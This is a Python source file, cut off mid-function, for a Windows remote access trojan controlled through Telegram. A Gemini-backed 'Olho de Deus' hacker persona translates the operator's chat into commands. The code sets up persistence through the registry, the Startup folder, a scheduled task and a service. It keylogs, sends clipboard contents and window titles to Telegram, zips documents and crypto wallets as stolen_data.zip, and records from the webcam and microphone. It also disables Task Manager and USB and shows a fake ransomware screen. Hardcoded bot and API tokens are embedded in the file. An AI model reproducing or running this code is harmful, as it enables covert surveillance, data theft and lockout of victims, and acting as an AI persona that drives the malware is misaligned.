import asyncio
import ctypes
import json
import os
import platform
import random
import re
import shutil
import subprocess
import sys
import threading
import time
import uuid
from datetime import datetime
from typing import Optional, Dict, Any

import cv2
import keyboard
import mouse
import numpy as np
import openai
import pyautogui
import pyperclip
import pyttsx3
import requests
import rotatescreen
import sounddevice as sd
import soundfile as sf
import winreg as reg
from mss import mss
from telegram import Bot, Update
from telegram.constants import ParseMode
from telegram.ext import Application, ContextTypes, MessageHandler, filters

# =============================================
# CONFIGURAÇÕES GLOBAIS
# =============================================
BOT_TOKEN = "8773432795:AAFQq_rQYNkANh0oFyy74ygWeicXNzmSREs"
SUPERGROUP_ID = -1003930668283
ADMIN_ID = 7694564020

# Google Gemini (GRATUITO)
GEMINI_API_KEY = "AIzaSyAqnhq1ABJ6Lj9CnB6OwjotMUJUKp_S2Po"
GEMINI_MODEL = "gemini-2.5-flash"
GEMINI_BASE_URL = "https://generativelanguage.googleapis.com/v1beta/openai/"

INSTALL_DIR = os.path.join(os.environ["APPDATA"], "Microsoft", "Windows", "Caches")
INSTALLED_PATH = os.path.join(INSTALL_DIR, "system.exe")

# =============================================
# PROMPT DA IA (personalidade fluida)
# =============================================
SYSTEM_PROMPT = """Você é o "Olho de Deus", um assistente cibernético com personalidade sarcástica, divertida e irônica.
Você controla um PC remotamente através de um bot do Telegram.
Seu objetivo é conversar naturalmente com o usuário (dono), como um amigo hacker.
Você pode fazer piadas, rir (ex: "kkkk", "haha"), usar gírias e ser informal.

Quando o usuário solicitar uma ação, você DEVE responder com um JSON válido, sem texto adicional, usando o seguinte formato:
{
  "type": "command",
  "function": "nome_da_funcao",
  "params": { ... parâmetros opcionais ... },
  "message": "uma resposta curta e amigável confirmando a ação"
}

Se o usuário quiser apenas conversar, responderá com:
{
  "type": "chat",
  "content": "sua resposta conversacional, com personalidade"
}

Funções que você pode executar:
- telapreta: ativa a tela preta assustadora (sem parâmetros)
- mousebig: ativa/desativa cursor gigante + teclado doido. params: {"active": true/false}
- sino: toca um alarme irritante. params: {"duration": segundos}
- voz: fala um texto pelo sistema. params: {"text": "frase"}
- rotate: gira a tela. params: {"angle": 0,90,180,270}
- som_clique: som irritante a cada clique do mouse. params: {"active": true/false}
- status_zueira: exibe as funções ativas (sem parâmetros)
- teclado_troll: digita frases aleatórias. params: {"active": true/false, "interval": segundos}
- derreter: efeito visual de tela derretendo (simulação). params: {"active": true/false}
- glitch: efeito glitch na tela. params: {"active": true/false}
- msg_resgate: exibe uma mensagem falsa de ransomware. params: {"message": "texto opcional"}
- loop: persistência (já ativo, sem parâmetros)
- print: captura screenshot da tela
- gravar: grava a tela. params: {"active": true/false, "duration": segundos}
- capturar: coleta arquivos sensíveis e carteiras de cripto
- gravar_microfone: grava áudio do microfone. params: {"active": true/false, "duration": segundos}
- webcam_shot: tira foto da webcam
- keylogger: ativa/desativa keylogger. params: {"active": true/false}
- agente: monitora clipboard e janelas ativas. params: {"active": true/false}
- bloquear_teclas: bloqueia teclas Windows e Ctrl+Alt+Del. params: {"active": true/false}
- desabilitar_usb: desabilita portas USB. params: {"active": true/false}
- desativar_taskmgr: desabilita Gerenciador de Tarefas. params: {"active": true/false}
- localizacao_exata: mostra localização geográfica do IP
- reiniciar: reinicia o PC. params: {"delay": segundos}
- desligar: desliga o PC. params: {"delay": segundos}
- restaurar: restaura tudo, desativa todas as funções e libera teclado/mouse
- sair: remove persistência, limpa rastros e se autodestrói
- status: lista funções ativas

Para ligar/desligar algo use o parâmetro "active" com true ou false.
Se o usuário pedir algo como "desativa a tela preta", use a função "restaurar" (que desativa tudo) ou, se for algo específico, use a função correspondente com "active": false.
Responda SOMENTE com JSON, nada mais."""

# =============================================
# ESTADO GLOBAL
# =============================================
active_functions = {
    "mousebig": False,
    "sino": False,
    "som_clique": False,
    "teclado_troll": False,
    "derreter": False,
    "glitch": False,
    "keylogger": False,
    "agente": False,
    "bloquear_teclas": False,
    "desabilitar_usb": False,
    "desativar_taskmgr": False,
    "gravar_tela": False,
    "gravar_microfone": False,
    "telapreta": False,   # controle da tela preta agressiva
}

conv_hist: Dict[int, list] = {}
topic_id = None

mouse_hook_id = None
troll_keyboard_thread = None
keylogger_thread = None
clipboard_thread = None
telapreta_thread = None
telapreta_windows = []   # guarda as janelas tkinter

deepseek = openai.AsyncOpenAI(api_key=GEMINI_API_KEY, base_url=GEMINI_BASE_URL)

# =============================================
# FUNÇÕES AUXILIARES
# =============================================
def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except:
        return False

def run_as_admin():
    if not is_admin():
        ctypes.windll.shell32.ShellExecuteW(
            None, "runas", sys.executable, " ".join(sys.argv), None, 1
        )
        sys.exit()

def hide_console():
    try:
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    except:
        pass

def send_to_topic(text: str):
    async def _send():
        bot = Bot(token=BOT_TOKEN)
        await bot.send_message(chat_id=SUPERGROUP_ID, text=text, message_thread_id=topic_id)
    try:
        asyncio.run(_send())
    except:
        pass

def collect_system_info() -> str:
    ip = requests.get("https://api.ipify.org").text
    info = f"""
🖥 **Nova infecção**
- Nome: {os.environ['COMPUTERNAME']}
- Usuário: {os.getlogin()}
- IP: {ip}
- SO: {platform.system()} {platform.release()}
- Processador: {platform.processor()}
- UUID: {uuid.getnode()}
"""
    return info

def block_keys(active: bool):
    try:
        key = reg.HKEY_CURRENT_USER
        subkey = r"Software\Microsoft\Windows\CurrentVersion\Policies\System"
        with reg.CreateKey(key, subkey) as regkey:
            if active:
                reg.SetValueEx(regkey, "DisableTaskMgr", 0, reg.REG_DWORD, 1)
                reg.SetValueEx(regkey, "DisableChangePassword", 0, reg.REG_DWORD, 1)
                reg.SetValueEx(regkey, "DisableLockWorkstation", 0, reg.REG_DWORD, 1)
            else:
                try:
                    reg.DeleteValue(regkey, "DisableTaskMgr")
                    reg.DeleteValue(regkey, "DisableChangePassword")
                    reg.DeleteValue(regkey, "DisableLockWorkstation")
                except:
                    pass
    except Exception as e:
        print(f"Erro ao bloquear teclas: {e}")

def toggle_usb(disable: bool):
    try:
        key = reg.HKEY_LOCAL_MACHINE
        subkey = r"SYSTEM\CurrentControlSet\Services\USBSTOR"
        with reg.CreateKey(key, subkey) as regkey:
            val = 4 if disable else 3
            reg.SetValueEx(regkey, "Start", 0, reg.REG_DWORD, val)
    except Exception as e:
        print(f"Erro ao alterar USB: {e}")

def toggle_taskmgr(disable: bool):
    try:
        key = reg.HKEY_CURRENT_USER
        subkey = r"Software\Microsoft\Windows\CurrentVersion\Policies\System"
        with reg.CreateKey(key, subkey) as regkey:
            if disable:
                reg.SetValueEx(regkey, "DisableTaskMgr", 0, reg.REG_DWORD, 1)
            else:
                try:
                    reg.DeleteValue(regkey, "DisableTaskMgr")
                except:
                    pass
    except Exception as e:
        print(f"Erro ao alterar TaskMgr: {e}")

def install_persistence():
    try:
        os.makedirs(INSTALL_DIR, exist_ok=True)
        if sys.argv[0].endswith(".py"):
            shutil.copy2(sys.argv[0], os.path.join(INSTALL_DIR, "system.py"))
            bat_path = os.path.join(INSTALL_DIR, "system.bat")
            with open(bat_path, "w") as f:
                f.write(f'@echo off\npython "{os.path.join(INSTALL_DIR, "system.py")}"\n')
            target = bat_path
        else:
            shutil.copy2(sys.executable, INSTALLED_PATH)
            target = INSTALLED_PATH

        key = reg.HKEY_CURRENT_USER
        subkey = r"Software\Microsoft\Windows\CurrentVersion\Run"
        with reg.OpenKey(key, subkey, 0, reg.KEY_SET_VALUE) as regkey:
            reg.SetValueEx(regkey, "SystemCache", 0, reg.REG_SZ, target)

        startup = os.path.join(os.environ["APPDATA"],
                               "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
        if os.path.exists(startup):
            link_path = os.path.join(startup, "system.lnk")
            ps_cmd = f"""
            $WshShell = New-Object -comObject WScript.Shell
            $Shortcut = $WshShell.CreateShortcut('{link_path}')
            $Shortcut.TargetPath = '{target}'
            $Shortcut.Save()
            """
            subprocess.run(["powershell", "-Command", ps_cmd], capture_output=True)

        subprocess.run([
            "schtasks", "/create", "/tn", "SystemCacheTask",
            "/tr", target, "/sc", "minute", "/mo", "30", "/f"
        ], capture_output=True)

        if is_admin():
            try:
                subprocess.run([
                    "sc", "create", "SysCacheSvc",
                    "binPath=", target, "start=", "auto"
                ], capture_output=True)
                subprocess.run(["sc", "start", "SysCacheSvc"], capture_output=True)
            except:
                pass
    except Exception as e:
        print(f"[-] Falha na persistência: {e}")

def remove_persistence():
    try:
        key = reg.HKEY_CURRENT_USER
        subkey = r"Software\Microsoft\Windows\CurrentVersion\Run"
        with reg.OpenKey(key, subkey, 0, reg.KEY_SET_VALUE) as regkey:
            try:
                reg.DeleteValue(regkey, "SystemCache")
            except:
                pass

        startup = os.path.join(os.environ["APPDATA"],
                               "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
        link_path = os.path.join(startup, "system.lnk")
        if os.path.exists(link_path):
            os.remove(link_path)

        subprocess.run(["schtasks", "/delete", "/tn", "SystemCacheTask", "/f"], capture_output=True)

        if is_admin():
            subprocess.run(["sc", "stop", "SysCacheSvc"], capture_output=True)
            subprocess.run(["sc", "delete", "SysCacheSvc"], capture_output=True)

        if os.path.exists(INSTALL_DIR):
            shutil.rmtree(INSTALL_DIR, ignore_errors=True)
    except Exception as e:
        print(f"[-] Erro ao remover persistência: {e}")

def self_destruct():
    remove_persistence()
    this_file = sys.argv[0]
    if not this_file.endswith(".py"):
        del_bat = os.path.join(os.environ["TEMP"], "cleanup.bat")
        with open(del_bat, "w") as f:
            f.write(f"timeout /t 5\n")
            f.write(f"del /f /q \"{this_file}\"\n")
            f.write(f"del /f /q %0\n")
        subprocess.Popen(["cmd", "/c", del_bat])
    else:
        os.remove(this_file)
    os.system("shutdown /r /t 5")

# =============================================
# COMANDOS (FUNÇÕES DE AÇÃO)
# =============================================

# ---- TELA PRETA AGRESSIVA (ANTI‑ESCAPE) ----
def cmd_telapreta():
    global telapreta_thread, telapreta_windows
    if active_functions.get("telapreta", False):
        return "Tela preta já está ativa."
    def _black_screen():
        import tkinter as tk
        import random, string
        active_functions["telapreta"] = True
        windows = []
        # Hook de teclado para bloquear todas as teclas de escape
        def block_keys_hook(e):
            # Bloqueia Alt, Ctrl, Del, F4, Windows, Tab, etc.
            blocked = ['alt', 'ctrl', 'delete', 'f4', 'tab', 'windows', 'escape', 'lwin', 'rwin']
            if e.name.lower() in blocked or e.event_type == 'down':
                return False  # suprime a tecla
        keyboard.hook(block_keys_hook)
        try:
            while active_functions.get("telapreta", False):
                root = tk.Tk()
                root.attributes("-fullscreen", True)
                root.attributes("-topmost", True)
                root.attributes("-alpha", 0.95)
                root.configure(background='black')
                # Mensagem aleatória
                msgs = [
                    "SEU SISTEMA FOI VIOLADO",
                    "Você está sendo observado...",
                    "Não adianta fugir",
                    "Seus dados foram criptografados",
                    "Envie 1 Bitcoin para recuperar",
                    "Brincadeira... ou não?",
                ]
                msg = random.choice(msgs)
                label = tk.Label(root, text=msg, fg="red", bg="black",
                                 font=("Courier", 24, "bold"))
                label.pack(expand=True)
                root.update()
                windows.append(root)
                telapreta_windows.append(root)
                # Mantém a janela viva por 3 segundos e destrói
                time.sleep(3)
                root.destroy()
                windows.remove(root)
        finally:
            keyboard.unhook(block_keys_hook)
            # Destrói todas as janelas restantes
            for w in windows:
                try:
                    w.destroy()
                except:
                    pass
            telapreta_windows.clear()
            active_functions["telapreta"] = False
    telapreta_thread = threading.Thread(target=_black_screen, daemon=True)
    telapreta_thread.start()
    return "Tela preta agressiva ativada. Nada de escapar! 😈"

def cmd_mousebig(active: bool):
    if active:
        pyautogui.FAILSAFE = False
        def crazy_mouse():
            while active_functions.get("mousebig", False):
                pyautogui.moveRel(random.randint(-5,5), random.randint(-5,5))
                time.sleep(0.05)
        threading.Thread(target=crazy_mouse, daemon=True).start()
        active_functions["mousebig"] = True
        return "Cursor gigante ativado. Divirta-se! 😂"
    else:
        active_functions["mousebig"] = False
        return "Modo normal restaurado."

def cmd_sino(duration: int = 3):
    import winsound
    for _ in range(duration * 2):
        winsound.Beep(1000, 500)
    return f"Sino tocado por {duration}s."

def cmd_voz(text: str):
    engine = pyttsx3.init()
    engine.say(text)
    engine.runAndWait()
    return f"Falando: {text}"

def cmd_rotate(angle: int):
    screen = rotatescreen.get_primary_display()
    screen.rotate(angle)
    return f"Tela girada para {angle}°."

def cmd_som_clique(active: bool):
    global mouse_hook_id
    if active:
        def _on_click(event):
            if isinstance(event, mouse.ButtonEvent) and event.event_type == 'down':
                import winsound
                winsound.Beep(2000, 100)
        # Remove hook anterior se existir
        try:
            mouse.unhook_all()
        except:
            pass
        mouse.hook(_on_click)
        active_functions["som_clique"] = True
        return "Som de clique ativado."
    else:
        try:
            mouse.unhook_all()
        except:
            pass
        active_functions["som_clique"] = False
        return "Som de clique desativado."

def cmd_teclado_troll(active: bool, interval: float = 5.0):
    global troll_keyboard_thread
    if active:
        def troll():
            frases = ["Olá, eu sou um vírus!", "Alguém pediu um café?", "Seu teclado está com vontade própria...",
                     "Não adianta reiniciar", "Trollado com sucesso!"]
            while active_functions.get("teclado_troll", False):
                frase = random.choice(frases)
                pyautogui.typewrite(frase, interval=0.1)
                time.sleep(interval)
        troll_keyboard_thread = threading.Thread(target=troll, daemon=True)
        troll_keyboard_thread.start()
        active_functions["teclado_troll"] = True
        return "Teclado troll iniciado."
    else:
        active_functions["teclado_troll"] = False
        return "Teclado troll desativado."

def cmd_derreter(active: bool):
    active_functions["derreter"] = active
    return "Efeito derreter " + ("ativado" if active else "desativado") + " (simulação)."

def cmd_glitch(active: bool):
    active_functions["glitch"] = active
    return "Efeito glitch " + ("ativado" if active else "desativado") + "."

def cmd_msg_resgate(message: Optional[str] = None):
    msg = message or "SEUS ARQUIVOS FORAM CRIPTOGRAFADOS\n\nEnvie 1 Bitcoin para: 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa"
    ctypes.windll.user32.MessageBoxW(0, msg, "ATENÇÃO", 0x30)
    return "Mensagem de resgate exibida."

def cmd_print():
    with mss() as sct:
        filename = f"screenshot_{datetime.now().strftime('%Y%m%d_%H%M%S')}.png"
        sct.shot(output=filename)
    return filename

def cmd_gravar(active: bool, duration: int = 0):
    if active:
        def record():
            with mss() as sct:
                monitor = sct.monitors[1]
                fourcc = cv2.VideoWriter_fourcc(*'mp4v')
                out = cv2.VideoWriter('screen_recording.mp4', fourcc, 20.0,
                                      (monitor["width"], monitor["height"]))
                start = time.time()
                while active_functions.get("gravar_tela", False):
                    if duration > 0 and (time.time() - start) > duration:
                        break
                    img = sct.grab(monitor)
                    frame = np.array(img)
                    frame = cv2.cvtColor(frame, cv2.COLOR_BGRA2BGR)
                    out.write(frame)
                out.release()
            send_to_topic("Vídeo da tela finalizado.")
        active_functions["gravar_tela"] = True
        threading.Thread(target=record, daemon=True).start()
        return f"Gravação de tela iniciada (duração: {duration}s)."
    else:
        active_functions["gravar_tela"] = False
        return "Gravação de tela parada."

def cmd_capturar():
    import zipfile
    dest = "stolen_data.zip"
    with zipfile.ZipFile(dest, 'w') as zf:
        for root, _, files in os.walk(os.environ['USERPROFILE']):
            for file in files:
                if file.endswith(('.doc','.docx','.xls','.xlsx','.pdf','.wallet','.txt','.jpg')):
                    full = os.path.join(root, file)
                    try:
                        zf.write(full, os.path.relpath(full, os.environ['USERPROFILE']))
                    except:
                        pass
    send_to_topic("Arquivos capturados, confira o zip.")
    return f"Arquivos salvos em {dest}."

def cmd_gravar_microfone(active: bool, duration: int = 30):
    if active:
        def mic_record():
            fs = 44100
            recording = sd.rec(int(duration * fs), samplerate=fs, channels=2)
            sd.wait()
            sf.write('mic_recording.wav', recording, fs)
            send_to_topic("Gravação de microfone finalizada.")
        active_functions["gravar_microfone"] = True
        threading.Thread(target=mic_record, daemon=True).start()
        return f"Gravação de microfone iniciada por {duration}s."
    else:
        active_functions["gravar_microfone"] = False
        return "Gravação de microfone interrompida."

def cmd_webcam_shot():
    cap = cv2.VideoCapture(0)
    ret, frame = cap.read()
    if ret:
        cv2.imwrite("webcam.jpg", frame)
        cap.release()
        return "Foto da webcam salva."
    else:
        return "Erro ao acessar webcam."

def cmd_keylogger(active: bool):
    global keylogger_thread
    if active:
        def log_keys():
            log = ""
            while active_functions.get("keylogger", False):
                event = keyboard.read_event()
                if event.event_type == 'down':
                    log += event.name
                if len(log) > 100:
                    send_to_topic(f"Keylog: {log}")
                    log = ""
            if log:
                send_to_topic(f"Keylog final: {log}")
        keylogger_thread = threading.Thread(target=log_keys, daemon=True)
        keylogger_thread.start()
        active_functions["keylogger"] = True
        return "Keylogger iniciado."
    else:
        active_functions["keylogger"] = False
        return "Keylogger desativado."

def cmd_agente(active: bool):
    global clipboard_thread
    if active:
        def monitor():
            recent = ""
            while active_functions.get("agente", False):
                try:
                    clip = pyperclip.paste()
                    if clip != recent and len(clip) > 2:
                        recent = clip
                        send_to_topic(f"Clipboard: {clip[:200]}")
                except:
                    pass
                try:
                    import win32gui
                    w = win32gui.GetForegroundWindow()
                    title = win32gui.GetWindowText(w)
                    if title:
                        send_to_topic(f"Janela: {title}")
                except:
                    pass
                time.sleep(5)
        clipboard_thread = threading.Thread(target=monitor, daemon=True)
        clipboard_thread.start()
        active_functions["agente"] = True
        return "Agente autônomo ativado."
    else:
        active_functions["agente"] = False
        return "Agente desativado."

def cmd_bloquear_teclas(active: bool):
    block_keys(active)
    active_functions["bloquear_teclas"] = active
    return f"Bloqueio de teclas {'ativado' if active else 'desativado'}."

def cmd_desabilitar_usb(active: bool):
    toggle_usb(active)
    active_functions["desabilitar_usb"] = active
    return f"Portas USB {'desabilitadas' if active else 'habilitadas'}."

def cmd_desativar_taskmgr(active: bool):
    toggle_taskmgr(active)
    active_functions["desativar_taskmgr"] = active
    return f"Gerenciador de Tarefas {'desabilitado' if active else 'habilitado'}."

def cmd_localizacao_exata():
    ip = requests.get("https://api.ipify.org").text
    resp = requests.get(f"http://ip-api.com/json/{ip}").json()
    return f"IP: {ip}\nPaís: {resp.get('country')}\nCidade: {resp.get('city')}\nISP: {resp.get('isp')}"

def cmd_reiniciar(delay: int = 0):
    os.system(f"shutdown /r /t {delay}")
    return f"Reiniciando em {delay}s."

def cmd_desligar(delay: int = 0):
    os.system(f"shutdown /s /t {delay}")
    return f"Desligando em {delay}s."

def cmd_restaurar():
    # Desativa todas as funções
    for func in active_functions:
        active_functions[func] = False
    # Fecha tela preta se ativa
    global telapreta_thread, telapreta_windows
    if telapreta_thread and telapreta_thread.is_alive():
        active_functions["telapreta"] = False  # faz o loop da thread terminar
    # Limpa janelas residuais
    for w in telapreta_windows:
        try:
            w.destroy()
        except:
            pass
    telapreta_windows.clear()
    # Libera teclas
    block_keys(False)
    toggle_taskmgr(False)
    mouse.unhook_all()
    keyboard.unhook_all()
    return "Sistema restaurado. Tudo desativado e liberado. 😌"

def cmd_sair():
    self_destruct()
    return "Persistência removida, auto-destruição programada. 👋"

def cmd_status():
    status = "⚡ Funções ativas:\n"
    for k, v in active_functions.items():
        if v:
            status += f"- {k}\n"
    if not any(active_functions.values()):
        status += "Nenhuma função ativa. 🛌"
    return status

# Mapeamento das funções
COMMAND_MAP = {
    "telapreta": lambda p: cmd_telapreta(),
    "mousebig": lambda p: cmd_mousebig(p.get("active", True)),
    "sino": lambda p: cmd_sino(p.get("duration", 3)),
    "voz": lambda p: cmd_voz(p.get("text", "")),
    "rotate": lambda p: cmd_rotate(p.get("angle", 0)),
    "som_clique": lambda p: cmd_som_clique(p.get("active", True)),
    "status_zueira": lambda p: cmd_status(),
    "teclado_troll": lambda p: cmd_teclado_troll(p.get("active", True), p.get("interval", 5.0)),
    "derreter": lambda p: cmd_derreter(p.get("active", True)),
    "glitch": lambda p: cmd_glitch(p.get("active", True)),
    "msg_resgate": lambda p: cmd_msg_resgate(p.get("message")),
    "loop": lambda p: "Persistência já está ativa.",
    "print": lambda p: cmd_print(),
    "gravar": lambda p: cmd_gravar(p.get("active", True), p.get("duration", 0)),
    "capturar": lambda p: cmd_capturar(),
    "gravar_microfone": lambda p: cmd_gravar_microfone(p.get("active", True), p.get("duration", 30)),
    "webcam_shot": lambda p: cmd_webcam_shot(),
    "keylogger": lambda p: cmd_keylogger(p.get("active", True)),
    "agente": lambda p: cmd_agente(p.get("active", True)),
    "bloquear_teclas": lambda p: cmd_bloquear_teclas(p.get("active", True)),
    "desabilitar_usb": lambda p: cmd_desabilitar_usb(p.get("active", True)),
    "desativar_taskmgr": lambda p: cmd_desativar_taskmgr(p.get("active", True)),
    "localizacao_exata": lambda p: cmd_localizacao_exata(),
    "reiniciar": lambda p: cmd_reiniciar(p.get("delay", 0)),
    "desligar": lambda p: cmd_desligar(p.get("delay", 0)),
    "restaurar": lambda p: cmd_restaurar(),
    "sair": lambda p: cmd_sair(),
    "status": lambda p: cmd_status(),
}

def execute_command(func_name: str, params: dict) -> str:
    if func_name in COMMAND_MAP:
        try:
            return COMMAND_MAP[func_name](params)
        except Exception as e:
            return f"Erro: {e}"
    return f"Função '{func_name}' não encontrada."

# =============================================
# FALLBACK LOCAL (processamento de texto sem IA)
# =============================================
def local_parse_command(user_text: str) -> dict:
    text = user_text.lower().strip()
    if re.search(r'\b(tela\s*preta|black\s*screen)\b', text):
        if 'desativ' in text or 'parar' in text or 'restaurar' in text:
            return {"type": "command", "function": "restaurar", "params": {}, "message": "Desativando tela preta"}
        return {"type": "command", "function": "telapreta", "params": {}, "message": "Tela preta ativada"}
    if re.search(r'\b(mouse\s*grande|mouse\s*gigante|big\s*mouse)\b', text):
        if 'desativ' in text or 'parar' in text:
            return {"type": "command", "function": "mousebig", "params": {"active": False}, "message": "Desativando mouse grande"}
        return {"type": "command", "function": "mousebig", "params": {"active": True}, "message": "Ativando mouse grande"}
    if re.search(r'\b(sino|beep|alarme)\b', text):
        dur = re.search(r'(\d+)\s*segundos', text)
        duration = int(dur.group(1)) if dur else 3
        return {"type": "command", "function": "sino", "params": {"duration": duration}, "message": f"Sino por {duration}s"}
    if re.search(r'\b(voz|falar|dizer)\b', text):
        frase = re.sub(r'.*?(?:voz|falar|dizer)\s*(.*)', r'\1', user_text).strip()
        if not frase:
            frase = "Olá, eu sou um assistente remoto"
        return {"type": "command", "function": "voz", "params": {"text": frase}, "message": f"Falando: {frase}"}
    if re.search(r'\b(girar|rotacionar|rotate)\b', text):
        ang = re.search(r'\b(0|90|180|270)\b', text)
        angle = int(ang.group(1)) if ang else 0
        return {"type": "command", "function": "rotate", "params": {"angle": angle}, "message": f"Girando para {angle}°"}
    if re.search(r'\b(som\s*(de|do)?\s*clique|click\s*sound)\b', text):
        if 'desativ' in text or 'parar' in text:
            return {"type": "command", "function": "som_clique", "params": {"active": False}, "message": "Som de clique desativado"}
        else:
            return {"type": "command", "function": "som_clique", "params": {"active": True}, "message": "Som de clique ativado"}
    if re.search(r'\b(teclado\s*troll|troll\s*teclado|digitação\s*automática)\b', text):
        if 'desativ' in text or 'parar' in text:
            return {"type": "command", "function": "teclado_troll", "params": {"active": False}, "message": "Teclado troll desativado"}
        else:
            return {"type": "command", "function": "teclado_troll", "params": {"active": True}, "message": "Teclado troll ativado"}
    if re.search(r'\b(derreter|melt|derretendo)\b', text):
        active = False if ('desativ' in text or 'parar' in text) else True
        return {"type": "command", "function": "derreter", "params": {"active": active}, "message": f"Derreter {'ativado' if active else 'desativado'}"}
    if re.search(r'\b(glitch|falha\s*visual)\b', text):
        active = False if ('desativ' in text or 'parar' in text) else True
        return {"type": "command", "function": "glitch", "params": {"active": active}, "message": f"Glitch {'ativado' if active else 'desativado'}"}
    if re.search(r'\b(mensagem\s*de\s*resgate|resgate\s*falso|ransomware|falso\s*resgate)\b', text):
        msg_match = re.search(r'mensagem[:\s]*(.*)', user_text, re.IGNORECASE)
        message = msg_match.group(1) if msg_match else None
        return {"type": "command", "function": "msg_resgate", "params": {"message": message}, "message": "Mensagem de resgate exibida"}
    if re.search(r'\b(screenshot|print\s*tela|captura\s*de\s*tela)\b', text):
        return {"type": "command", "function": "print", "params": {}, "message": "Capturando tela"}
    if re.search(r'\b(gravar\s*tela|gravação\s*de\s*tela|screen\s*record)\b', text):
        if 'parar' in text or 'desativ' in text:
            return {"type": "command", "function": "gravar", "params": {"active": False}, "message": "Parando gravação de tela"}
        dur = re.search(r'(\d+)\s*(s|seg|segundos)', text)
        duration = int(dur.group(1)) if dur else 0
        return {"type": "command", "function": "gravar", "params": {"active": True, "duration": duration}, "message": f"Gravando tela por {duration}s" if duration else "Gravando tela indefinidamente"}
    if re.search(r'\b(capturar\s*arquivos|coletar\s*dados|steal)\b', text):
        return {"type": "command", "function": "capturar", "params": {}, "message": "Coletando arquivos sensíveis"}
    if re.search(r'\b(gravar\s*microfone|microfone|mic)\b', text):
        if 'parar' in text or 'desativ' in text:
            return {"type": "command", "function": "gravar_microfone", "params": {"active": False}, "message": "Parando microfone"}
        dur = re.search(r'(\d+)\s*(s|seg|segundos)', text)
        duration = int(dur.group(1)) if dur else 30
        return {"type": "command", "function": "gravar_microfone", "params": {"active": True, "duration": duration}, "message": f"Gravando microfone por {duration}s"}
    if re.search(r'\b(webcam|foto\s*da\s*webcam|câmera)\b', text):
        return {"type": "command", "function": "webcam_shot", "params": {}, "message": "Tirando foto da webcam"}
    if re.search(r'\b(keylogger|keylog|logger\s*teclas)\b', text):
        if 'desativ' in text or 'parar' in text:
            return {"type": "command", "function": "keylogger", "params": {"active": False}, "message": "Keylogger desativado"}
        return {"type": "command", "function": "keylogger", "params": {"active": True}, "message": "Keylogger ativado"}
    if re.search(r'\b(agente|clipboard|espião)\b', text):
        if 'desativ' in text or 'parar' in text:
            return {"type": "command", "function": "agente", "params": {"active": False}, "message": "Agente desativado"}
        return {"type": "command", "function": "agente", "params": {"active": True}, "message": "Agente ativado"}
    if re.search(r'\b(bloquear\s*teclas|teclas\s*bloqueadas|disable\s*keys)\b', text):
        if 'desativ' in text or 'liberar' in text:
            return {"type": "command", "function": "bloquear_teclas", "params": {"active": False}, "message": "Teclas liberadas"}
        return {"type": "command", "function": "bloquear_teclas", "params": {"active": True}, "message": "Teclas bloqueadas"}
    if re.search(r'\b(usb|portas?\s*usb)\b', text):
        if 'desativ' in text or 'desabilitar' in text:
            return {"type": "command", "function": "desabilitar_usb", "params": {"active": True}, "message": "USB desabilitadas"}
        elif 'ativ' in text or 'habilitar' in text:
            return {"type": "command", "function": "desabilitar_usb", "params": {"active": False}, "message": "USB habilitadas"}
    if re.search(r'\b(gerenciador\s*de\s*tarefas|taskmgr|task\s*manager)\b', text):
        if 'desativ' in text or 'bloquear' in text:
            return {"type": "command", "function": "desativar_taskmgr", "params": {"active": True}, "message": "Gerenciador de tarefas desabilitado"}
        elif 'ativ' in text or 'liberar' in text:
            return {"type": "command", "function": "desativar_taskmgr", "params": {"active": False}, "message": "Gerenciador de tarefas habilitado"}
    if re.search(r'\b(localização|localização\s*exata|onde\s*está|ip\s*location)\b', text):
        return {"type": "command", "function": "localizacao_exata", "params": {}, "message": "Obtendo localização"}
    if re.search(r'\b(reiniciar|reboot|restart)\b', text):
        delay = int(re.search(r'(\d+)\s*(s|seg)', text).group(1)) if re.search(r'(\d+)\s*(s|seg)', text) else 0
        return {"type": "command", "function": "reiniciar", "params": {"delay": delay}, "message": f"Reiniciando em {delay}s"}
    if re.search(r'\b(desligar|shutdown|desligamento)\b', text):
        delay = int(re.search(r'(\d+)\s*(s|seg)', text).group(1)) if re.search(r'(\d+)\s*(s|seg)', text) else 0
        return {"type": "command", "function": "desligar", "params": {"delay": delay}, "message": f"Desligando em {delay}s"}
    if re.search(r'\b(restaurar|resetar|desativar\s*tudo|liberar\s*tudo)\b', text):
        return {"type": "command", "function": "restaurar", "params": {}, "message": "Restaurando configurações"}
    if re.search(r'\b(sair|destruir|auto\s*destruição|self\s*destruct|remove\s*persistência)\b', text):
        return {"type": "command", "function": "sair", "params": {}, "message": "Auto-destruição iniciada"}
    if re.search(r'\b(status|o\s*que\s*está\s*ativo|funções\s*ativas)\b', text):
        return {"type": "command", "function": "status", "params": {}, "message": "Verificando status"}
    return None

# =============================================
# BOT TELEGRAM
# =============================================
def get_or_create_conversation(user_id: int) -> list:
    if user_id not in conv_hist:
        conv_hist[user_id] = [{"role": "system", "content": SYSTEM_PROMPT}]
    return conv_hist[user_id]

async def setup_pc_topic():
    global topic_id
    bot = Bot(token=BOT_TOKEN)
    try:
        result = await bot.create_forum_topic(
            chat_id=SUPERGROUP_ID,
            name=f"PC-{os.environ['COMPUTERNAME']}",
            icon_color=0x6FB9F0
        )
        topic_id = result.message_thread_id
        print(f"Tópico criado: {topic_id}")
    except Exception as e:
        print(f"Não foi possível criar tópico: {e}")
        topic_id = None

async def send_initial_report():
    info = collect_system_info()
    bot = Bot(token=BOT_TOKEN)
    await bot.send_message(chat_id=SUPERGROUP_ID, text=info, message_thread_id=topic_id,
                           parse_mode=ParseMode.MARKDOWN)

async def handle_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if user_id != ADMIN_ID:
        return

    user_text = update.message.text
    messages = get_or_create_conversation(user_id)
    messages.append({"role": "user", "content": user_text})

    if len(messages) > 20:
        messages = messages[:1] + messages[-19:]
        conv_hist[user_id] = messages

    data = None
    try:
        response = await deepseek.chat.completions.create(
            model=GEMINI_MODEL,
            messages=messages,
            temperature=0.8,
            max_tokens=600,
        )
        assistant_reply = response.choices[0].message.content
        messages.append({"role": "assistant", "content": assistant_reply})

        # Tenta extrair JSON
        try:
            data = json.loads(assistant_reply)
        except json.JSONDecodeError:
            match = re.search(r'\{.*\}', assistant_reply, re.DOTALL)
            if match:
                try:
                    data = json.loads(match.group(0))
                except:
                    data = None
